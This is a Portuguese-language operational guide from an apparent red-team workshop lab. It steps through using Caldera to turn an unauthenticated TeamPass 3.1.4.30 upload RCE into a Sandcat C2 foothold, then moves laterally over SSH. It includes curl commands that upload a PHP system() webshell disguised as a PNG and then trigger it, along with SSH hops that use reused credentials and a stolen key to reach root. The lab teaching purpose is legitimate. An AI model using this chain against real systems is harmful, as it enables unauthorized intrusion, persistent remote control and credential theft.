# Manual de uso do Caldera — passo a passo da operação

> **Diário da pesquisa**, publicado com edições mínimas (sem credenciais e sem caminhos pessoais). IPs e caminhos são os do lab original da palestra (FreeBSD em 192.168.122.215; BSDCorp em 192.168.150.43 e, depois, 192.168.122.43). No lab criado pelo `lab.sh`, o FreeBSD é 192.168.77.10 e a BSDCorp é 192.168.77.20. Arquivos internos citados e não publicados ficaram como registro histórico.

Guia **resumido e operacional** de como conduzir a operação de red team usando o Caldera, do
acesso inicial ao C2 e à movimentação lateral. Serve como "cola" durante a pesquisa/workshop; os
detalhes de *por quê* cada coisa funciona estão nos arquivos cruzados ao final.

> **Legenda de status:** ✅ validado no lab · 🧩 vetor implementado mas ainda não executado ponta a
> ponta · ⚠️ inferência ainda não validada (não tratar como fato).

## Topologia (o que conversa com o quê)

- **Servidor Caldera** → roda na **VM FreeBSD** (`security/caldera` 5.3.0), UI em
  `http://<IP-da-VM>:8888`. A tela inicial mostra `http://0.0.0.0:8888` (bind em todas as
  interfaces — ver ⚠️ no passo 2).
- **Alvos** → os containers **Linux** da BSDCorp (ex.: `teampass-web`), alcançáveis a partir da VM
  em `http://192.168.122.1:8081`. O agente Sandcat compila nativamente para Linux (e para FreeBSD —
  ver `config_caldera_troubleshooting.md`).
- **Direção do beacon:** o alvo precisa alcançar o Caldera de volta. O endereço que o agente usa
  para beaconar vem de `app.contact.http` na config do servidor.

---

## Passo 0 — Pré-requisitos (uma vez só)

- [ ] Caldera de pé na VM: `service caldera start` → UI responde. ✅ (ver `config_caldera.md`)
- [ ] Payloads do Sandcat **compilados** no servidor (`sandcat.go-linux`, `-freebsd`, ...). ✅
      Gerados por `plugins/sandcat/update-agents.sh` após o fix do symlink `go`
      (`config_caldera_troubleshooting.md`, seção 2). Sem isso a UI não tem binário para servir.
- [ ] Confirmar `app.contact.http` aponta para um IP que o **alvo enxerga** (não `0.0.0.0`). ⚠️

## Passo 1 — Acesso inicial: encontrar uma falha que dê RCE (TA0001)

O Caldera **não** faz o acesso inicial por você — ele entra depois que você já tem execução de
comando. Então primeiro:

1. Encontrar/explorar uma vulnerabilidade no alvo que resulte em **execução de comando**.
   - No lab BSDCorp: RCE **não autenticado** no TeamPass 3.1.4.30 — bypass de controle de acesso
     pré-auth (`?index.php`, 2a) + upload irrestrito via `sources/upload.files.php`
     (GHSA-988j-pf6f-2m2r, 2b) → RCE no `teampass-web`. Não precisa de login. 🧩
2. Confirmar o RCE com um marcador bobo antes de ir adiante (ex.: um `PWN:` ecoado), para separar
   "o vetor funciona" de "o agente subiu".

**Resultado esperado:** você consegue rodar um comando arbitrário no alvo (ainda pontual, não
persistente). É exatamente esse "comando único" que o próximo passo transforma em C2.

## Passo 2 — Gerar o agente Sandcat no Caldera (TA0011 / T1071)

Na **VM FreeBSD**, pela UI do Caldera:

1. Sidebar esquerda → **agents** (seção CAMPAIGNS), ou o botão **Manage Agents →** no dashboard.
2. Botão **"Deploy an agent"**.
3. Escolher o agente **Sandcat (`54ndc47`)**.
4. Selecionar a **plataforma do alvo** (aqui: **linux**) e o **grupo** (padrão `red`).
5. A UI gera um **one-liner** (`curl`/`wget`) que:
   - baixa o binário Sandcat do servidor,
   - aponta para o endereço de `app.contact.http`,
   - registra o agente no grupo escolhido.

> 🧩 **Pendente capturar:** o texto literal desse one-liner (gerado dinamicamente pela UI) ainda não
> foi copiado para a pesquisa — ver `config_caldera.md`. Ao rodar este passo pela primeira vez,
> **colar o comando real aqui**.

> ⚠️ **Cuidado com `0.0.0.0`:** se `app.contact.http` estiver como `0.0.0.0`, o one-liner nasce com
> uma URL não-roteável e o alvo não consegue beaconar de volta. Usar o IP da VM que o container
> enxerga. (Nota separada: já houve um crash distinto com `app.contact.websocket: 0.0.0.0` no
> FreeBSD — ver `config_caldera_troubleshooting.md`.)

## Passo 3 — Entregar o one-liner pelo RCE (botar o Sandcat no payload)

Agora o one-liner do passo 2 vira o **payload** do RCE do passo 1 — é o elo que liga os dois:

```sh
# Em vez do marcador de teste, o payload executa o deploy do Sandcat:
#   <?php system('<one-liner-do-passo-2>'); ?>
# No lab, entregue pelo mesmo upload irrestrito do 2b (sem auth, ?index.php) e disparado por um GET:
curl -s -F "name=sandcat.php" \
     -F "file=@sandcat_payload.png;filename=a.png;type=image/png" \
     "http://192.168.122.1:8081/sources/upload.files.php?index.php"
curl -s "http://192.168.122.1:8081/<path_to_files_folder>/sandcat.php"   # dispara o deploy
```

O alvo baixa o Sandcat do Caldera e o executa. No `teampass-web` o processo roda como o usuário do
**php-fpm** (não root) — e esse container está nas 3 redes Docker (`net_dmz` + `net_interna` + `net_teampass_db`) e faz a ponte `net_dmz`↔`net_interna`, então o agente
já nasce com visão da rede interna. 🧩

## Passo 4 — Confirmar o agente (o `paw`)

Voltar à UI → **agents**. O card do dashboard deve virar **"1 Agents"** e aparecer uma linha com um
**`paw`** (identificador único do agente). A partir daqui o alvo é um foothold **persistente e
orquestrável**, não mais um `curl` único.

## Passo 5 — Rodar uma operation (executar ATT&CK no agente)

1. **abilities / adversaries** — escolher um **adversary** (perfil = conjunto de abilities/TTPs). Para
   começar, perfis simples do **Stockpile** como *Discovery* ou *Hunter*.
2. **operations** → **criar operação** apontando para o **grupo de agentes** (`red`) + o **adversary**
   + um **planner** (ex.: `atomic`, que envia uma ability por vez).
3. **Iniciar.** O Caldera executa as abilities no agente e mostra o resultado por passo.

## Passo 6 — Movimentação lateral (novos agentes por hop) (TA0008)

Cada salto para uma nova máquina **dropa um novo Sandcat** → novo `paw` na UI. No lab:

```sh
ssh ana@workstation-financeiro       # cred reusada (pass1) -> dropa Sandcat (paw #2)   ✅
ssh carlos@workstation-ti            # senha fraca -> coleta chave ed25519 (paw #3)      🧩
ssh -i id_ed25519 backupadm@servidor-backup && sudo whoami   # chave -> root (paw #4)    ✅
```

Cada hop pode ser feito **manualmente** (para ensinar) **e** como **ability do Caldera** (para
mostrar orquestração) — o workshop mostra os dois.

## Passo 7 — Coleta e relatório

- Exfil/credenciais coletadas aparecem como **facts** nas operations.
- Plugin **debrief** → gera o relatório da operação (timeline, técnicas ATT&CK, agentes).
- Plugin **compass** → visualizar cobertura ATT&CK.

---

## Checklist rápido da operação

- [ ] 1. RCE confirmado no alvo (marcador de teste)
- [ ] 2. One-liner do Sandcat gerado na UI (plataforma correta) — **e capturado no doc**
- [ ] 3. `app.contact.http` roteável para o alvo (não `0.0.0.0`)
- [ ] 4. One-liner entregue via o RCE; agente aparece com `paw`
- [ ] 5. Operation criada e executada
- [ ] 6. Lateral: novos `paw` por hop
- [ ] 7. Debrief gerado

## Referências cruzadas

- `config_caldera.md` — fluxo da UI, terminologia (ability/adversary/operation), item pendente do one-liner.
- `config_caldera_troubleshooting.md` — compilação dos payloads (fix do symlink `go`), crash do `websocket: 0.0.0.0`.
- `config_freebsd.md` — instalação, pós-instalação (`update-agents.sh`/`update-shells.sh`), rede/`pf`.
- `bsdcorp/plano-de-operacao.md` — a operação BSDCorp completa (fases, alvos, IPs, abilities).
- `bsdcorp/caso-de-uso.md` — a cadeia de ataque ponta a ponta narrada.
